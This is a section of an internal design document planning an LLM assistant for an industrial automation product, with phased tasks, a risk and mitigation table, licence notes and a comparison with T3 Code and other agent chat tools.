## 4. Phased plan

Effort: S ≈ under a week, M ≈ 1–3 weeks, L ≈ over 3 weeks, for one developer working with
agents.

### Phase 0: fix the copilot (S, 2–3 days)

- Register map: apply through the Modbus register handler, or better a `voltrus-project/1`
  fragment through the plan/apply path, so `modbus_registers` rows are created; reject
  addresses that are missing or out of range; restrict the prompt to the five `RegisterType`
  values; keep `register_area`.
- Alarm thresholds: exact key match only; check warn < crit and the tag range.
- Equipment template: correct `source_type`; number the instances.
- `ProposalReview`: show the parse error instead of approving the original.
- Providers: read `stop_reason`/`finish_reason` and report truncation; map 401/429 (with
  `retry-after`); share one `reqwest::Client`; scrub and data-frame all five prompts; record
  `requested_by`.
- Decide on the panel: leave it unmounted (and say so in the docs) until Phase 1 replaces it.

### Phase 1: assistant that reads and proposes (M, about 2 weeks) — first release

Scope chosen to fit two weeks:

- `src/tools/runner.rs` extracted from `protocol.rs`; MCP behaviour unchanged (existing MCP
  tests stay green).
- Streaming with tool calls for Anthropic and OpenAI-compatible (covers OpenAI, Ollama, LM
  Studio, OpenRouter); capability flags; bundled `models.json`.
- Agent loop with step and token caps, cancellation, settlement, and `interrupted` on restart.
- Tables `ai_threads`, `ai_runs`, `ai_messages`, `ai_tool_calls`, `ai_usage`; the thread routes;
  the SSE run stream with resume.
- Client panel: thread list, streaming Markdown (remote images off), collapsible tool groups,
  Stop, error banners, context chip (screen + selected tag), status line with model and tokens.
- Writes: operate and configuration tool calls become **single-action proposals** using the
  existing confirmation logic, shown as cards with Apply/Reject. Apply goes through the
  browser with the user's credential.
- Not in Phase 1: attachments, change-set diffs, inline charts, four-eyes, rollback.

Exit test: on the WTP scenario, "why is FT-101 alarming?" answers from live values, history and
alarms in under 6 tool calls on Claude and on a local Qwen-class model through Ollama.
"Acknowledge it" produces a card that applies only after a click.

### Phase 2: change sets, charts, governance (M, 2–3 weeks)

- `propose_change_set` with the YAML fragment → plan with values (`before`/`after`, secrets
  redacted) → `ChangeSetReview` with row selection → apply in one transaction → snapshot and
  rollback.
- Base-revision check, proposal expiry, optional four-eyes, Part 11 signature on Apply,
  audit link to the thread.
- Inline trend, alarm-list and tag-table cards; `explain_alarm`; `search_docs` (FTS).
- Usage page, per-user daily budgets, a price table the admin can edit; `local_only` network
  mode.

### Phase 3: documents and retiring the wizards (M–L, 3–4 weeks)

- Attachments: CSV/XLSX I/O lists (deterministic mapping + model gap-fill), PDF datasheets
  through pdf.js with page citations, images for vision models.
- Register-map **Test read** before apply.
- Slash recipes in the composer (`/register-map`, `/alarm-limits`, `/rename`, `/dashboard`,
  `/flow`) that replace the five wizards; remove `/api/v1/ai/generate/*` and
  `client/src/copilot/` after one release with a deprecation note.

### Phase 4: the engineering agent (L)

Run the [ai-engineering.md](ai-engineering.md) track inside the assistant: whole plant from an
I/O list as one change set, simulator test loop (`voltrus project test`), `render_screen` so the
agent can look at what it built, long runs in the background that survive navigation, and a
plan card for multi-step work. Same tools over MCP for Claude Code users.

---

## 5. Risks

| Risk | Likelihood / impact | Mitigation |
|---|---|---|
| **An LLM-initiated process write** reaches a valve or setpoint | Low / severe | The model cannot write (§2.2 rule 1); Apply is a browser request by a person; the write policy (range, rate, writable flag, reason) still applies; no "always allow"; operators get only operate tools; read-only `Ask` mode is the default for viewers; audit per apply. |
| **Made-up addresses, types or scaling** in register maps | High / high (wrong data looks plausible) | Validate against `RegisterType` and address ranges; flag overlapping 32-bit registers; require `page:line` citations; Test read before apply; show low-confidence rows unchecked by default. |
| **Wrong-target changes** (fuzzy matching, stale plan) | Medium / high | Exact natural keys from the project format; base-revision check; row-level diff. |
| **Prompt injection** from tag names, alarm text or datasheets | Medium / medium | §2.10: structure over prompt; no remote image or link rendering; role-scoped tools. |
| **Data leaving the site** to a cloud LLM | Depends on the customer / contractual | Provider badge always visible; `local_only` mode; admin consent text on first cloud setup; scrubber as an extra. |
| **Cost overrun** from long loops or large tool results | Medium / low–medium | Step cap, per-run, per-thread and per-day token caps, result truncation, compaction, prompt caching, usage page. |
| **Weak local models** (poor tool calling) | High / medium | Small-model profile, fewer tools, repair retry, honest "this model can't do X" via capability flags; recommend a minimum model class in the docs after the Phase 1 exit test. |
| **Pi resources** (memory, SD-card wear) | Low / medium | No new runtime; concurrent-run cap; row writes per item, not per token; attachment caps. |
| **Two code paths drift** (MCP vs assistant) | Medium / high | One `ToolRunner` (§2.4); MCP tests run against it; the assistant gets no tool that bypasses `from_handler`. |
| **Liability or marketing over-claim** ("AI runs your plant") | Medium / high | Position it as an assistant that proposes, with human approval and audit; publish only measured benchmarks. |

**Licences of things considered:**

- T3 Code is MIT (`LICENSE`, © 2026 T3 Tools Inc.). Only ideas were taken; no code was copied.
  Its `TRADEMARK.md` bars use of the "T3 Code" name and branding, so do not name it in product
  UI or marketing. Citing it in this internal doc is fine.
- pdf.js is Apache-2.0 and `marked` is MIT; both are compatible with the core's AGPL-3.0.
- lightweight-charts is Apache-2.0 and is already a dependency; its NOTICE asks for
  attribution, so check this when adding inline charts.
- Rust agent crates (`rig`, `genai`, `async-openai`) are reported as MIT/Apache; this is not
  verified, and they are not needed.
- Model weights are the customer's choice, under their own licences (for example Llama
  community licence, Qwen and Gemma terms); state in the docs that Voltrus does not ship
  weights.
- Cloud provider terms (data use and retention) are between the customer and the provider; the
  settings page should link to them.

---

## 6. Reference: what T3 Code does, and what to take

Studied from a shallow clone of https://github.com/pingdotgg/t3code at commit `00070b8`
(2026-11-24), read only; nothing was installed or run. T3 Code is a control plane for external
coding agents (Claude Code, Codex, …). It does not run its own LLM loop, so its *agent* plumbing
is adapter and orchestration code, and its *chat UX* is the part that transfers most directly.

| Topic | How T3 Code does it (evidence in the clone) | Take for Voltrus |
|---|---|---|
| Durable state | Commands → events → projections committed in one SQLite transaction; side effects through an outbox; "effects tied to a lost provider process are retired on recovery rather than replayed" (`docs/internals/01_architecture.md`) | Persist each settled item; mark runs `interrupted` on restart; never replay. |
| Status vocabulary | Run status `preparing…running, waiting, completed, interrupted, failed, cancelled, rolled_back`; item kinds `assistant_message, reasoning, plan, tool_call, approval_request, user_input_request…` (`packages/contracts/src/orchestrationV2.ts:718-729, 907-936`) | Same idea, smaller set (§3.3). |
| Failure classes | `usage_limit, provider_error, transport_error, permission_error, validation_error, unknown`; "producers must redact credentials" (`orchestrationV2.ts`, `OrchestrationV2ProviderFailureClass`) | §2.8 classes with one banner action each. |
| Tool-call collapsing | Consecutive calls grouped into one sentence ("Read 3 files, ran 2 commands and performed 1 other action"), a failure flag, at most 2 named groups (`packages/client-runtime/src/work-log/presentation.ts`, `summarizeToolGroup`); per-tool present/past/failed sentences (`t3ToolSentences.ts`); visibility setting `showAll / hideSuccessful` (`workEntryHiddenByToolCallVisibility`); expanded body shows input JSON and output (`apps/web/src/components/chat/TimelineWorkEntryRow.logic.ts`, `buildToolCallExpandedBody`) | `ToolGroup` + `labels` on `Tool` (§2.4, §3.2). |
| Approvals | Inline and composer variants; options Cancel / Decline / Always allow this session / Approve; warning icon with tooltip (`ComposerPendingApprovalActions.tsx`); "ensure every request can be declined", "never emulate missing permission modes" (`docs/internals/03_providers.md`); a typed reply declines with feedback (`docs/user/permission-modes.md`); admins cap the broadest mode (`docs/user/managed-policy.md`) | Proposal cards; role-based mode ceiling; **no** "always allow" for plant writes. |
| Plan review | Collapsible plan card (collapses above 900 characters or 20 lines), copy, download, save (`ProposedPlanCard.tsx`) | `ChangeSetReview`, which needs a structured diff rather than Markdown. |
| Streaming | Markdown split into stable blocks so only the tail re-renders (`markdownStreamBlocks.ts`); live stream capped at 1000 items / 8 MB (`apps/server/src/orchestration-v2/LiveStreamBudget.ts`) | Same in `AssistantMessage` and the SSE ring buffer. |
| Interrupt, queue, steer | Stop; follow-ups queue or steer; queued messages are kept after a stop or restart (`docs/user/composer.md` "Send while the agent is working", "Queued messages") | Stop + queue in Phase 1; no steering (simpler and safer). |
| Rewind | "Edit from here" rewinds the conversation, optionally restoring files from a checkpoint; "does not undo external actions" (`composer.md` "Edit an earlier prompt") | Don't offer conversational rewind as an undo; plant rollback is a separate, audited config-snapshot action. |
| Attachments | Caps: 120 k input chars, 100 attachments, 10 MB images, 50 MB files (`packages/contracts/src/chatAttachment.ts`); "attachments stay outside the project workspace" (`03_providers.md`) | §2.7 caps; store in SQLite, never in project files. |
| Providers and models | Adapter per provider; orchestration reads capabilities, not names; bundled model manifest for offline startup; "Default is a sentinel, not a model ID"; gate Stop on turn-started; settle every terminal path; classify quota errors (`03_providers.md`) | §2.9 and §2.5. |
| Usage | Token, cache and estimated-cost views per model, clearly labelled as estimates (`docs/user/usage.md`) | `ai_usage` + usage page; label costs as estimates. |
| Connection | One retry owner; transport health shown separately from data freshness; reconnect never auto-replays mutations (`docs/internals/09_connection-runtime.md`) | `useRunStream` rules (§3.2). |
| Error text | Pulls the nested provider `error.message` out of JSON blobs for the banner (`ThreadErrorBanner.tsx`) | Same, plus truncation and key stripping. |

**What not to take:** the scale. T3 Code has ~410 files in `components/chat` alone, Effect-based
services, multi-environment relay, worktrees and checkpoints. Voltrus needs one panel, one loop,
three wire formats and SQLite rows.

### Other agent chat UIs (brief)

- **Claude.ai / Claude Code** *(from general knowledge, not verified for this doc)*: streaming
  with tool calls shown as collapsible steps; Claude Code asks before each tool call according
  to permission settings, has a plan mode that proposes before acting, interrupts with Esc,
  and resumes sessions from local history. Take: plan-then-act and per-call permission.
- **Cursor agent mode** *(general knowledge, not verified)*: edits shown as per-file diffs to
  accept or reject by hunk, plus checkpoints to restore. Take: row-level accept/reject in
  `ChangeSetReview`.
- **Ignition (Inductive Automation)** *(verified by web search, 2026-11-24)*: the official MCP
  Module for 8.3 has been in early access since February 2026, with full release expected
  around February 2027. It exposes Ignition to *external* LLM clients, and reportedly will not
  include an Ignition-native MCP client. Third-party servers exist, e.g. Artek-MCP (96 tools,
  read-only by default, $4,000 per gateway) and open-source `ignition-mcp` projects.
  [Corso Systems](https://corsosystems.com/posts/ignition-mcp-module-use-ai-and-llms-with-ignition),
  [IA forum](https://forum.inductiveautomation.com/t/mcp-module-early-access/113966?page=2),
  [Artek-MCP](https://artekis.io/community/artek-mcp).
  **Positioning:** a native in-app assistant on the same tools as the MCP server is something
  Ignition does not plan to ship.
- **Siemens Industrial Copilot** *(verified by web search)*: the Engineering Copilot for TIA
  Portal writes and explains SCL and creates first WinCC Unified visualisations (Xcelerator
  Marketplace, since July 2024). The Operations copilot explains machine error codes from
  manuals and history, sold as an on-premises bundle with a Simatic IPC. It is subscription and
  quote-only. [Siemens press](https://press.siemens.com/global/en/pressrelease/siemens-industrial-copilot-expanded-adopted-thyssenkrupp),
  [CES 2026](https://news.siemens.com/en-us/siemens-unveils-technologies-to-accelerate-the-industrial-ai-revolution-at-ces-2026/).
  **Positioning:** Voltrus can offer the operations and engineering assistant in one place,
  BYO model or air-gapped on the customer's own LAN GPU box, with no hardware bundle.
